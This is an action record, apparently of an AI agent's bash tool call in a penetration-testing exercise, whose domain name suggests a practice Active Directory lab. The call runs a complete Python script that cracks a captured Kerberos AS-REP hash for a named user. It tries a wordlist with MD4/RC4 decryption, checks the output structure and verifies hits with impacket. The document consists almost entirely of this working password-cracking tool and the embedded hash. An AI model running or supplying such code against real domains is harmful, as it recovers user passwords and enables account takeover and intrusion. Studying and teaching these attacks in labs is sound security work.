# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"python3 - \u003c\u003c'PY'\nimport time\nfrom Crypto.Hash import MD4\nfrom Crypto.Cipher import ARC4\nfrom impacket.krb5.crypto import Key\nfrom impacket.krb5 import crypto\nH='$krb5asrep$23$brandon.stark@NORTH.SEVENKINGDOMS.LOCAL:a491346c9edfc326c1bd67b16e81bbe7$b593e4f2e87b28335d633b0ad4b16c6631cae83550cd9e9c597be0ab70790dd2e123c8598ac87dceb84fa08b657dd0918473b83b7050d0346f04ece028aa2656a8ffc1872908955f3c2c8f43d981c7ea325c6c3f7a4751f3caecfe5632830785ccaf3a6adbd088ce5a5e78936b5e39e7963fcb38c3e33e8c62a067e8f5dfcc517ccf5527eb9cc2d404d0e6fc2e76cd55772910b72c65c5f8f69ae0036674d39072e9078f0ec79af5b618be39d995ad03ec669905976bc8afba132cd82df085f5c660386699cd589457da7ad88a550829b3e95ad3c0089a394dbc5481155a1467f28ae2c0a46c7b4a64d441bc3eb813e4ab8a64cf5ba5057a948161139e19ed2402afc882e928'\np=H.split('$'); checksum=bytes.fromhex(p[3].split(':')[1]); ct=bytes.fromhex(p[4]); full=checksum+ct\net=crypto._enctype_table[23]\nn=len(ct)\ndef ok(pt):\n    if len(pt)\u003c4 or pt[0]!=0x79: return False\n    b=pt[1]\n    if b==0x81: return pt[2]==n-3\n    if b==0x82: return int.from_bytes(pt[2:4],'big')==n-4\n    return False\nhits=[]; t0=time.time(); cnt=0\nwith open('/tmp/rk.tmp','rb') as f:\n    for line in f:\n        pw=line.rstrip(b'\\r\\n')\n        if not pw: continue\n        h=MD4.new(); h.update(pw.decode('latin-1').encode('utf-16le')); d=h.digest()\n        pt=ARC4.new(d).decrypt(ct); cnt+=1\n        if ok(pt):\n            hits.append(pw.decode('latin-1'))\n            print('candidate', hits[-1], flush=True)\n            break\n        if cnt % 3000000 == 0: print('progress', cnt, f'{time.time()-t0:.0f}s', flush=True)\nprint('scanned', cnt, f'{time.time()-t0:.0f}s', 'candidates:', hits)\nfor c in hits:\n    h=MD4.new(); h.update(c.encode('utf-16le'))\n    try:\n        et.decrypt(Key(23, h.digest()), full); print('VERIFIED by impacket:', c)\n    except Exception as e:\n        print('rejected:', c, type(e).__name__)\nPY","timeout":600},"identifier":"crack_asrep_proper_check"}
```

